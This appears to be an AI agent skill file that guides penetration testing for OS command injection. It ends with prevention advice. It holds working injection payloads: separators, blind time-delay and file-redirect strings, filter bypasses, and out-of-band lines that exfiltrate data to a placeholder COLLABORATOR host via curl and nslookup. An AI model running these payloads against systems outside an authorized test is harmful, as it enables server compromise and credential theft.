---
name: os-command-injection
description: "Find and exploit OS command injection in parameters, headers, filenames, and APIs: command separators, in-band output, blind time-based, redirection, OAST exfiltration, and prevention. Use when testing for shell injection."
---

# OS command injection

OS command injection (shell injection) happens when user input reaches a shell
command without safe handling, allowing arbitrary commands on the server.

Related skills: `server-side-template-injection`, `file-upload`, `ssrf`.

## 1. Detect

Inject command separators and observe output or behavior:

Common separators (Windows and Unix): `&`, `&&`, `|`, `||`
Unix-only: `;`, newline (`%0a`), backticks `` `cmd` ``, `$(cmd)`

Example in a stock-check parameter:

```text
& echo aiwefwlguh &
```

If the string is echoed or the response changes, injection is likely.

Try breaking out of quoted contexts with `"` or `'` before injecting.

## 2. Useful recon commands

| Purpose | Linux | Windows |
|---|---|---|
| Current user | `whoami` | `whoami` |
| OS/version | `uname -a` | `ver` |
| Network config | `ifconfig` / `ip addr` | `ipconfig /all` |
| Connections | `netstat -an` | `netstat -an` |
| Processes | `ps -ef` | `tasklist` |

Use a trailing separator after the injected command to isolate it from
remaining arguments.

## 3. Blind command injection

When command output is not returned in the response:

- **Time delay**:
  ```text
  & ping -c 10 127.0.0.1 &
  & sleep 10 &
  ```
  (Windows: `ping -n 10 127.0.0.1`)
- **Output redirection to web root**:
  ```text
  & whoami > /var/www/static/whoami.txt &
  ```
  Then request `/whoami.txt`.
- **Out-of-band (OAST)**:
  ```text
  & nslookup COLLABORATOR &
  & nslookup `whoami`.COLLABORATOR &
  & curl http://COLLABORATOR/$(whoami) &
  ```
  Poll the collector for DNS/HTTP interactions and exfiltrated data.

## 4. Bypasses and edge cases

- Try all separators and encodings (URL-encoded, double-encoded, whitespace
  variants, `$IFS`, newline).
- If input is inside quotes, close the quote first.
- If spaces/keywords are blocked, use shell expansion (`${IFS}`), wildcards,
  base64/decoding, or environment variables.
- Command injection can hide in filenames (upload/download), HTTP headers,
  hostnames passed to `ping`/`nslookup`, image processing, backup/export jobs,
  and LLM/tool APIs.
- Test both in-band and blind paths; a blind injection is still critical.

## 5. Exploitation

Use command execution to read files, environment variables, credentials, and
source code; pivot to internal services; or establish a controlled callback.
Keep payloads minimal and avoid destructive commands. Do not run persistence or
lateral movement unless explicitly in scope.

## 6. Prevention

- Avoid shelling out to OS commands; use safer platform APIs/libraries instead.
- If unavoidable, validate against a strict allowlist (e.g. only alphanumeric
  IDs) and avoid passing user input to a shell.
- Never rely on escaping/filtering shell metacharacters; it is error-prone.
- Run with least privilege and restrict outbound network access.
